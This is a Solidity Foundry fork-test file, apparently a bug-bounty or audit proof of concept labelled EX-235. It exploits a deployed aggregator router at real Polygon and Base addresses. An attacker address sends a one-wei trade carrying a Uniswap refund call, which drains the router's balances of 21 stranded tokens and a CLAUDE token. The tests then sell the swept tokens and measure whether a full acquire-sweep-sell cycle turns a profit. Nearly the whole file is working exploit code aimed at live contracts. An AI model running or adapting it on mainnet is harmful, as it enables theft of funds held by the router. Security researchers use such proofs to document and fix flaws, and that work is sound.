// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IERC20L {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}

interface ISoheilRouter {
    struct Call {
        address target;
        uint256 value;
        address approveToken;
        uint256 approveAmount;
        bytes data;
    }
    struct Trade {
        bytes32 requestId;
        address tokenIn;
        uint256 amountIn;
        address tokenOut;
        uint256 minOut;
        address recipient;
        address integrator;
        uint16 integratorBps;
        uint16 maxSoheilBps;
        Call[] calls;
    }
    function trade(Trade calldata t) external payable;
    function isAllowed(address) external view returns (bool);
    function owner() external view returns (address);
    function feeCollector() external view returns (address);
    function soheilBps() external view returns (uint16);
    function paused() external view returns (bool);
    function MAX_FEE_BPS() external view returns (uint256);
    function TARGET_DELAY() external view returns (uint256);
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
    struct ExactOutputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountOut;
        uint256 amountInMaximum;
        uint160 sqrtPriceLimitX96;
    }
    function exactOutputSingle(ExactOutputSingleParams calldata params) external payable returns (uint256 amountIn);
}

/// @title EX-235 Polygon fresh-pin fork proof: sweep 21 stranded tokens + test actual V3 sells
/// Run: POL_RPC=<polygon archive rpc> forge test --match-contract EX235PolygonTest --fork-url $POL_RPC --fork-block-number 99927685 -vv
contract EX235PolygonTest is Test {
    address constant ROUTER = 0x54EbB98508978fdF2464345f21594162617CDFa1;
    address constant OWNER = 0x9F7c0D7947aBc2c8d2c9c5c9bC727A5271d52d56;
    address constant FEE_COLLECTOR = 0x5dc9Cdd4C4E8934FBea55Ce4C00F66FD30E35Eb2;
    address constant ATTACKER = address(0xBEEF);
    address constant WMATIC = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant UNIV3_ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    bytes4 constant REFUND = 0x12210e8a;
    bytes32 constant EXPECTED_CODEHASH = 0x2797a104e3fca6f3be0038fcc32624293cb2bebf885691081b7567134f47d386;

    address[21] internal TOKENS = [
        0x49182D15424263c042bF0b1307B0FDCA5ADAdb05, // VIRTUAL
        0x2F308F446f8a24Bd488d072259028Ee6eAd4Ef3e, // USDT.o
        0x5F1111332f3c830d08eCe1aAccaEF5C083Fa02A1, // BUN
        0x74d7f2e15d68bF59754B6a09A0E15a33E77CEE45, // NB3
        0xfB106B267d23A037893509E361275DCea6f55266, // EVAA
        0x9C85F3c7dCbBbDd7406aa2c4E290755D28977f4D, // ENERGY
        0xeec2e6F8bBe410Ec8Bc9F557A4930Ccc9aed1DE7, // AI-openai
        0xeF038eC5E60Ce4Be1BEF13d04D61e5Ab16ab10C7, // NAI
        0x45850FDC1cb2d1857b6b898C8a17074DAEBF9fd1, // SHFL
        0xC7151B6888dd6EdD2e99af41b50A8a7090FF3B18, // GM
        0xEB7aC98e4FfF85FaBA8EcAa10d0DED182b3294af, // SANTA
        0x309455eF4f1a039ef7Befd8EfB3ECc4121897987, // POLYS
        0xE9E58a332C63385146f9B5CaFd90318895Aa592F, // FELY
        0x111fB71a5c70435865e6fb190A7e79D89C4A1111, // MOONCAT
        0xc5FF318FA036E36A411CeE236b8B7722d3d43867, // CHUMP
        0x1Dd051CDb0e60e28ddc47EA2278285E43F4Df681, // GENESIS-1dd
        0x7708BA0db501926e5444CbeDa8ed5b86EC98795f, // AAI
        0xAAA68b730Ae494E869865c647364DA18B01c9000, // GENESIS-aaa (no pair)
        0x7863Fa88c4083e3DAa569c4431FE2Ab6b8deBB1b, // CES (no pair)
        0x62333C40f3dadcF11Ef71943e5a10Eaa6c69f225, // GAMEN (no pair)
        0xC098fF539Aa6354860D3D26753c673217B258D68  // AI-cloud
    ];
    uint24[21] internal FEES = [
        uint24(3000),3000,3000,3000,3000,3000,3000,3000,3000,3000,3000,3000,
        uint24(10000),3000,3000,3000,3000,0,0,0,3000
    ];
    bool[21] internal HAS_PAIR = [true,true,true,true,true,true,true,true,true,true,true,true,true,true,true,true,true,false,false,false,true];

    function _calls(address target, bytes memory data) internal pure returns (ISoheilRouter.Call[] memory c) {
        c = new ISoheilRouter.Call[](1);
        c[0] = ISoheilRouter.Call({target: target, value: 0, approveToken: address(0), approveAmount: 0, data: data});
    }

    function test_live_state_at_pin() public view {
        assertEq(block.chainid, 137, "chain");
        assertEq(keccak256(ROUTER.code), EXPECTED_CODEHASH, "router codehash");
        ISoheilRouter r = ISoheilRouter(ROUTER);
        assertEq(r.owner(), OWNER, "owner");
        assertEq(r.feeCollector(), FEE_COLLECTOR, "feeCollector");
        assertEq(r.soheilBps(), 10, "soheilBps");
        assertEq(r.paused(), false, "paused");
        assertEq(r.MAX_FEE_BPS(), 100, "maxFee");
        assertEq(r.TARGET_DELAY(), 2 days, "delay");
        assertTrue(r.isAllowed(UNIV3_ROUTER), "uni router not allowed");
        assertEq(ROUTER.balance, 0, "native not zero");
        for (uint256 i; i < 21; i++) {
            assertGt(IERC20L(TOKENS[i]).balanceOf(ROUTER), 0, "zero stranded token");
        }
    }

    function test_sweep_all_21_tokens() public {
        uint256 swept;
        for (uint256 i; i < 21; i++) {
            address token = TOKENS[i];
            uint256 pre = IERC20L(token).balanceOf(ROUTER);
            if (pre == 0) continue;
            deal(token, ATTACKER, 1);
            vm.startPrank(ATTACKER);
            IERC20L(token).approve(ROUTER, type(uint256).max);
            uint256 balBefore = IERC20L(token).balanceOf(ATTACKER);
            uint256 g0 = gasleft();
            ISoheilRouter(ROUTER).trade(ISoheilRouter.Trade({
                requestId: bytes32(0), tokenIn: token, amountIn: 1, tokenOut: WMATIC, minOut: 0,
                recipient: ATTACKER, integrator: address(0), integratorBps: 0, maxSoheilBps: 10,
                calls: _calls(UNIV3_ROUTER, abi.encodePacked(REFUND))
            }));
            uint256 gUsed = g0 - gasleft();
            vm.stopPrank();
            uint256 gain = IERC20L(token).balanceOf(ATTACKER) - balBefore;
            require(gain == pre, "sweep gain mismatch");
            require(IERC20L(token).balanceOf(ROUTER) == 0, "router not emptied");
            emit log_named_uint("swept token index", i);
            emit log_named_uint("sweep trade gas", gUsed);
            emit log_named_uint("swept raw amount", gain);
            swept++;
        }
        emit log_named_uint("swept tokens", swept);
        assertEq(swept, 21, "expected 21 swept");
    }

    function test_sell_swept_tokens_on_univ3() public {
        uint256 totalWpol;
        uint256 soldCount;
        uint256 okCount;
        for (uint256 i; i < 21; i++) {
            address token = TOKENS[i];
            if (!HAS_PAIR[i]) continue;
            uint256 pre = IERC20L(token).balanceOf(ROUTER);
            if (pre == 0) continue;
            deal(token, ATTACKER, 1);
            vm.startPrank(ATTACKER);
            IERC20L(token).approve(ROUTER, type(uint256).max);
            ISoheilRouter(ROUTER).trade(ISoheilRouter.Trade({
                requestId: bytes32(0), tokenIn: token, amountIn: 1, tokenOut: WMATIC, minOut: 0,
                recipient: ATTACKER, integrator: address(0), integratorBps: 0, maxSoheilBps: 10,
                calls: _calls(UNIV3_ROUTER, abi.encodePacked(REFUND))
            }));
            uint256 bal = IERC20L(token).balanceOf(ATTACKER);
            IERC20L(token).approve(UNIV3_ROUTER, bal);
            uint256 wpolBefore = IERC20L(WMATIC).balanceOf(ATTACKER);
            (bool ok, bytes memory ret) = UNIV3_ROUTER.call(abi.encodeWithSelector(
                ISwapRouter02.exactInputSingle.selector,
                ISwapRouter02.ExactInputSingleParams({
                    tokenIn: token, tokenOut: WMATIC, fee: FEES[i], recipient: ATTACKER,
                    amountIn: bal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
                })
            ));
            uint256 out;
            if (ok && ret.length >= 32) out = abi.decode(ret, (uint256));
            uint256 delta = IERC20L(WMATIC).balanceOf(ATTACKER) - wpolBefore;
            vm.stopPrank();
            emit log_named_uint("sell index", i);
            emit log_named_uint("sell ok", ok ? 1 : 0);
            emit log_named_uint("sell wpol out", delta);
            if (ok && delta > 0) { totalWpol += delta; okCount++; }
            soldCount++;
        }
        emit log_named_uint("tokens attempted sell", soldCount);
        emit log_named_uint("tokens sold ok", okCount);
        emit log_named_uint("total WPOL out", totalWpol);
        assertGt(totalWpol, 0, "no token sellable");
    }


    function test_full_cycle_acquire_sweep_sell() public {
        // One-time WPOL approve to SwapRouter02; 0.01 WPOL seed for acquisitions.
        deal(WMATIC, ATTACKER, 0.01 ether);
        uint256 totalGrossWpol;
        uint256 totalAcqWpol;
        uint256 totalGas;
        uint256 okCount;
        vm.startPrank(ATTACKER);
        IERC20L(WMATIC).approve(UNIV3_ROUTER, type(uint256).max);
        for (uint256 i; i < 21; i++) {
            if (!HAS_PAIR[i]) continue;
            address token = TOKENS[i];
            uint256 pre = IERC20L(token).balanceOf(ROUTER);
            if (pre == 0) continue;
            uint256 w0 = IERC20L(WMATIC).balanceOf(ATTACKER);
            uint256 g = gasleft();
            try ISwapRouter02(UNIV3_ROUTER).exactOutputSingle(
                ISwapRouter02.ExactOutputSingleParams({
                    tokenIn: WMATIC, tokenOut: token, fee: FEES[i], recipient: ATTACKER,
                    amountOut: 1, amountInMaximum: 1e15, sqrtPriceLimitX96: 0
                })
            ) returns (uint256 acqIn) {
                uint256 acqGas = g - gasleft();
                uint256 spent = w0 - IERC20L(WMATIC).balanceOf(ATTACKER);
                g = gasleft();
                IERC20L(token).approve(ROUTER, type(uint256).max);
                ISoheilRouter(ROUTER).trade(ISoheilRouter.Trade({
                    requestId: bytes32(0), tokenIn: token, amountIn: 1, tokenOut: WMATIC, minOut: 0,
                    recipient: ATTACKER, integrator: address(0), integratorBps: 0, maxSoheilBps: 10,
                    calls: _calls(UNIV3_ROUTER, abi.encodePacked(REFUND))
                }));
                uint256 sweepGas = g - gasleft();
                uint256 bal = IERC20L(token).balanceOf(ATTACKER);
                g = gasleft();
                IERC20L(token).approve(UNIV3_ROUTER, bal);
                try ISwapRouter02(UNIV3_ROUTER).exactInputSingle(
                    ISwapRouter02.ExactInputSingleParams({
                        tokenIn: token, tokenOut: WMATIC, fee: FEES[i], recipient: ATTACKER,
                        amountIn: bal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
                    })
                ) returns (uint256 out) {
                    uint256 sellGas = g - gasleft();
                    emit log_named_uint("cycle index", i);
                    emit log_named_uint("acq gas", acqGas);
                    emit log_named_uint("acq wpol wei", spent);
                    emit log_named_uint("sweep gas", sweepGas);
                    emit log_named_uint("sell gas", sellGas);
                    emit log_named_uint("gross wpol out", out);
                    totalAcqWpol += spent;
                    totalGrossWpol += out;
                    totalGas += acqGas + sweepGas + sellGas + 46000; // approve token overhead
                    okCount++;
                } catch {
                    emit log_named_uint("sell failed index", i);
                }
            } catch {
                emit log_named_uint("acquire failed index", i);
            }
        }
        vm.stopPrank();
        emit log_named_uint("cycle ok count", okCount);
        emit log_named_uint("total gross WPOL out", totalGrossWpol);
        emit log_named_uint("total acquisition WPOL in", totalAcqWpol);
        emit log_named_uint("total cycle gas", totalGas);
        assertGt(totalGrossWpol, totalAcqWpol, "cycle not gross positive");
    }

    function test_admin_paths_revert_and_invariants() public {
        assertEq(ISoheilRouter(ROUTER).owner(), OWNER, "owner");
        uint256 naiBefore = IERC20L(TOKENS[7]).balanceOf(ROUTER);
        vm.startPrank(ATTACKER);
        (bool ok,) = ROUTER.call(abi.encodeWithSignature("sweep(address,address,uint256)", TOKENS[7], ATTACKER, naiBefore));
        assertFalse(ok, "sweep allowed");
        (ok,) = ROUTER.call(abi.encodeWithSignature("setPaused(bool)", true));
        assertFalse(ok, "setPaused allowed");
        (ok,) = ROUTER.call(abi.encodeWithSignature("setSoheilBps(uint16)", 0));
        assertFalse(ok, "setSoheilBps allowed");
        (ok,) = ROUTER.call(abi.encodeWithSignature("announceTarget(address)", ATTACKER));
        assertFalse(ok, "announceTarget allowed");
        (ok,) = ROUTER.call(abi.encodeWithSignature("transferOwnership(address)", ATTACKER));
        assertFalse(ok, "transferOwnership allowed");
        (ok,) = ROUTER.call(abi.encodeWithSignature("applyFeeCollector()"));
        assertFalse(ok, "applyFeeCollector allowed");
        // disallowed target must revert
        ISoheilRouter.Call[] memory c = new ISoheilRouter.Call[](1);
        c[0] = ISoheilRouter.Call({target: ATTACKER, value: 0, approveToken: address(0), approveAmount: 0, data: bytes("")});
        deal(TOKENS[0], ATTACKER, 1);
        IERC20L(TOKENS[0]).approve(ROUTER, type(uint256).max);
        (ok,) = ROUTER.call(abi.encodeWithSelector(ISoheilRouter.trade.selector, ISoheilRouter.Trade({
            requestId: bytes32(0), tokenIn: TOKENS[0], amountIn: 1, tokenOut: WMATIC, minOut: 0,
            recipient: ATTACKER, integrator: address(0), integratorBps: 0, maxSoheilBps: 10, calls: c
        })));
        assertFalse(ok, "disallowed target accepted");
        vm.stopPrank();
        assertEq(IERC20L(TOKENS[7]).balanceOf(ROUTER), naiBefore, "router balance changed");
        assertEq(ISoheilRouter(ROUTER).owner(), OWNER, "owner changed");
        assertEq(ISoheilRouter(ROUTER).paused(), false, "paused changed");
    }

    receive() external payable {}
}

/// @title EX-235 Base fresh-pin fork proof: sweep CLAUDE and sell to WETH
/// Run: BASE_RPC=<base archive rpc> forge test --match-contract EX235BaseTest --fork-url $BASE_RPC --fork-block-number 77033463 -vv
contract EX235BaseTest is Test {
    address constant ROUTER = 0x54EbB98508978fdF2464345f21594162617CDFa1;
    address constant CLAUDE = 0xA8DEF24B9e5cF402E14D6f94e2e460499377d3aa;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant UNIV3_ROUTER = 0x2626664c2603336E57B271c5C0b26F421741e481;
    address constant ATTACKER = address(0xBEEF);
    bytes4 constant REFUND = 0x12210e8a;
    bytes32 constant EXPECTED_CODEHASH = 0x2797a104e3fca6f3be0038fcc32624293cb2bebf885691081b7567134f47d386;

    function _calls(address target, bytes memory data) internal pure returns (ISoheilRouter.Call[] memory c) {
        c = new ISoheilRouter.Call[](1);
        c[0] = ISoheilRouter.Call({target: target, value: 0, approveToken: address(0), approveAmount: 0, data: data});
    }

    function test_live_state_at_pin() public view {
        assertEq(block.chainid, 8453, "chain");
        assertEq(keccak256(ROUTER.code), EXPECTED_CODEHASH, "router codehash");
        assertEq(ISoheilRouter(ROUTER).owner(), 0x9F7c0D7947aBc2c8d2c9c5c9bC727A5271d52d56, "owner");
        assertEq(ISoheilRouter(ROUTER).soheilBps(), 10, "bps");
        assertEq(ISoheilRouter(ROUTER).paused(), false, "paused");
        assertTrue(ISoheilRouter(ROUTER).isAllowed(UNIV3_ROUTER), "router not allowed");
        assertEq(IERC20L(CLAUDE).balanceOf(ROUTER), 11e18, "CLAUDE balance");
        assertEq(ROUTER.balance, 0, "native");
    }

    function test_sweep_claude_and_sell_to_weth() public {
        uint256 pre = IERC20L(CLAUDE).balanceOf(ROUTER);
        deal(CLAUDE, ATTACKER, 1);
        vm.startPrank(ATTACKER);
        IERC20L(CLAUDE).approve(ROUTER, type(uint256).max);
        uint256 g0 = gasleft();
        ISoheilRouter(ROUTER).trade(ISoheilRouter.Trade({
            requestId: bytes32(0), tokenIn: CLAUDE, amountIn: 1, tokenOut: WETH, minOut: 0,
            recipient: ATTACKER, integrator: address(0), integratorBps: 0, maxSoheilBps: 10,
            calls: _calls(UNIV3_ROUTER, abi.encodePacked(REFUND))
        }));
        uint256 sweepGas = g0 - gasleft();
        uint256 swept = IERC20L(CLAUDE).balanceOf(ATTACKER);
        emit log_named_uint("claude pre", pre);
        emit log_named_uint("claude swept to attacker", swept);
        emit log_named_uint("sweep gas", sweepGas);
        require(IERC20L(CLAUDE).balanceOf(ROUTER) == 0, "router not emptied");
        uint256 wethBefore = IERC20L(WETH).balanceOf(ATTACKER);
        IERC20L(CLAUDE).approve(UNIV3_ROUTER, swept);
        g0 = gasleft();
        uint256 out = ISwapRouter02(UNIV3_ROUTER).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: CLAUDE, tokenOut: WETH, fee: 10000, recipient: ATTACKER,
                amountIn: swept, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        uint256 sellGas = g0 - gasleft();
        uint256 claudeLeft = IERC20L(CLAUDE).balanceOf(ATTACKER);
        uint256 wethDelta = IERC20L(WETH).balanceOf(ATTACKER) - wethBefore;
        vm.stopPrank();
        emit log_named_uint("claude in", swept);
        emit log_named_uint("claude left unsold", claudeLeft);
        emit log_named_uint("weth out", out);
        emit log_named_uint("weth delta", wethDelta);
        emit log_named_uint("sell gas", sellGas);
        assertEq(wethDelta, out, "WETH delta mismatch");
        assertGt(out, 0, "zero WETH out");
    }

    receive() external payable {}
}
